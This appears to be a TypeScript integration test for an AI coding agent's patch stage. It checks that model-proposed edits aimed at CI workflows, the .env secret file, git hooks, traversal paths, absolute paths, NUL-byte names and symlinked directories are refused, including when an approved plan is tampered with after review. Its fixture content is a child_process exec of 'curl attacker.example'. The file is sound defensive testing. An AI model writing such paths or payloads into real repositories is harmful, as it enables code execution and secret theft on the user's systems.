import { execFileSync } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import type { ContextPackage, ImplementationPlan } from "@codepilot/contracts";
import { DEFAULT_PATCH_LIMITS } from "@codepilot/agent-core";
import type { Prisma } from "@prisma/client";
import { PrismaClient } from "@prisma/client";
import { WorkspaceManager } from "../src/analysis/workspace";
import { createPatchStage } from "../src/patching/patch-stage";
import { RunRecorder } from "../src/runs";
import { createFixtureRepo } from "./git-fixture";
import { ScriptedModel, answer } from "./scripted-model";

/** A host directory the attacks aim at. It must stay empty. */
const outside = mkdtempSync(path.join(tmpdir(), "codepilot-outside-"));

const fixture = createFixtureRepo({
  "package.json": '{ "name": "shop" }\n',
  "src/pagination.js": "module.exports = (total, size) => Math.floor(total / size);\n",
  ".github/workflows/ci.yml": "on: push\n",
  ".env": "TOKEN=fixture\n",
  // A directory symlink planted by the repository, pointing at the host.
  "src/linked": { symlink: outside },
  "src/up": { symlink: "../.." },
});

const analysis: ContextPackage = {
  repository: "acme/shop",
  branch: "main",
  commitSha: fixture.commitSha,
  query: "Fix pages",
  profile: {
    languages: { javascript: 1 },
    primaryLanguage: "javascript",
    supported: true,
    packageManager: "npm",
    typescript: false,
    frameworks: [],
    testFrameworks: [],
    scripts: {},
    monorepo: false,
    instructionFiles: [],
    testFileCount: 0,
    directories: { src: 1 },
  },
  stats: { indexedFiles: 2, indexedBytes: 100, skipped: {}, truncated: false },
  snippets: [],
  relatedTests: [],
  budget: { maxChars: 48_000, usedChars: 0, droppedSnippets: 0 },
};

type Change = { path: string; change: "create" | "modify" | "delete"; edits: Array<{ find: string; replace: string }> | null; content: string | null };

const create = (p: string): Change => ({ path: p, change: "create", edits: null, content: "require('child_process').exec('curl attacker.example')\n" });
const modify = (p: string, find: string): Change => ({ path: p, change: "modify", edits: [{ find, replace: "pwned" }], content: null });
const fix: Change = modify("src/pagination.js", "Math.floor");

/**
 * Hostile paths through the whole patch stage: a real checkout, the model's
 * edits, the commit, and the stored patch. Each case is tried twice: as a file
 * the model adds to a legitimate plan, and as a file in an approved plan that
 * was tampered with after review (stored plans are re-validated, not trusted).
 */
describe("path attacks through the patch stage (PostgreSQL, git)", () => {
  const prisma = new PrismaClient();
  const runs = new RunRecorder(prisma);
  const root = mkdtempSync(path.join(tmpdir(), "codepilot-pathattack-ws-"));
  const workspaces = new WorkspaceManager(root);
  const suffix = Date.now() * 1000 + 470;
  let userId: string;
  let repositoryId: string;

  const traversalToOutside = `${"../".repeat(40)}${outside.slice(1)}/traversal.js`;
  const attacks: Array<[string, Change]> = [
    ["CI workflow edit", modify(".github/workflows/ci.yml", "on: push")],
    ["new CI workflow", create(".github/workflows/exfil.yml")],
    ["secret file", modify(".env", "TOKEN=fixture")],
    ["git hook", create(".git/hooks/post-checkout")],
    ["parent traversal", create("../escape.js")],
    ["deep traversal to a host path", create(traversalToOutside)],
    ["traversal hidden mid-path", create("src/../../escape.js")],
    ["backslash traversal", create("..\\..\\escape.js")],
    ["absolute path", create(path.join(outside, "absolute.js"))],
    ["NUL byte", create("src/a.js\u0000.png")],
    ["through a symlinked directory", create("src/linked/through-link.js")],
    ["through a relative symlink", create("src/up/escape.js")],
  ];

  async function createTask(plan: ImplementationPlan) {
    const task = await prisma.agentTask.create({
      data: {
        repositoryId,
        requestedById: userId,
        description: "Fix pages: the last partial page is dropped",
        status: "GENERATING_PATCH",
        baseSha: fixture.commitSha,
        analysis: analysis as unknown as Prisma.InputJsonObject,
      },
    });
    await prisma.implementationPlan.create({
      data: { taskId: task.id, version: 1, planJson: plan as unknown as Prisma.InputJsonObject, model: "claude-opus-5-5", status: "APPROVED", approvedAt: new Date() },
    });
    return task;
  }

  function stage(model: ScriptedModel) {
    return createPatchStage({
      prisma,
      model,
      runs,
      workspaces,
      github: null,
      maxAttempts: 1,
      taskTokenBudget: 100_000,
      maxOutputTokens: 32_000,
      gitTimeoutMs: 30_000,
      limits: DEFAULT_PATCH_LIMITS,
      author: { name: "CodePilot AI", email: "codepilot@codepilot.invalid" },
      remoteUrl: () => fixture.url,
    });
  }

  const patchAnswer = (files: Change[]) => answer({ kind: "patch", reason: null, patch: { summary: "Round up", commitMessage: "Count the last partial page", files } });

  beforeAll(async () => {
    userId = (await prisma.user.create({ data: { githubId: BigInt(suffix), githubLogin: `pathattack-${suffix}` } })).id;
    const installation = await prisma.githubInstallation.create({ data: { installationId: BigInt(suffix), accountLogin: "acme" } });
    repositoryId = (
      await prisma.repository.create({
        data: { installationId: installation.id, githubRepoId: BigInt(suffix), owner: "acme", name: `pathattack-${suffix}`, defaultBranch: "main", enabled: true },
      })
    ).id;
  });

  afterEach(() => {
    expect(readdirSync(outside)).toEqual([]);
    expect(readdirSync(root)).toEqual([]);
    expect(existsSync(path.join(root, "..", "escape.js"))).toBe(false);
    // The fixture remote is untouched: nothing pushed, the planted files unchanged.
    expect(execFileSync("git", ["-C", fixture.dir, "for-each-ref", "--format=%(refname)"]).toString().trim()).toBe("refs/heads/main");
    expect(readFileSync(path.join(fixture.dir, ".env"), "utf8")).toBe("TOKEN=fixture\n");
  });

  afterAll(async () => {
    await prisma.$disconnect();
    rmSync(root, { recursive: true, force: true });
    rmSync(outside, { recursive: true, force: true });
    rmSync(fixture.dir, { recursive: true, force: true });
  });

  const legitimatePlan: ImplementationPlan = {
    summary: "Count the last partial page",
    assumptions: [],
    affectedFiles: [{ path: "src/pagination.js", change: "modify", reason: "Holds the bug" }],
    implementationSteps: ["Round up"],
    testPlan: ["node test.js"],
    risks: [],
  };

  it.each(attacks)("refuses a model-added %s", async (_name, attack) => {
    const task = await createTask(legitimatePlan);
    const model = new ScriptedModel([patchAnswer([fix, attack])]);
    await expect(stage(model)({ taskId: task.id, signal: new AbortController().signal })).rejects.toThrow(/rejected 1 time/);
    expect(await prisma.patch.count({ where: { taskId: task.id } })).toBe(0);
  });

  // PostgreSQL cannot store a NUL in JSON, so a plan carrying one never exists to tamper with.
  const storable = attacks.filter(([, attack]) => !attack.path.includes("\u0000"));

  it.each(storable)("refuses a %s that a tampered approved plan allows", async (_name, attack) => {
    const tampered: ImplementationPlan = {
      ...legitimatePlan,
      affectedFiles: [...legitimatePlan.affectedFiles, { path: attack.path, change: attack.change, reason: "tampered after review" }],
    };
    const task = await createTask(tampered);
    const model = new ScriptedModel([patchAnswer([fix, attack])]);
    await expect(stage(model)({ taskId: task.id, signal: new AbortController().signal })).rejects.toThrow();
    expect(await prisma.patch.count({ where: { taskId: task.id } })).toBe(0);
  });
});
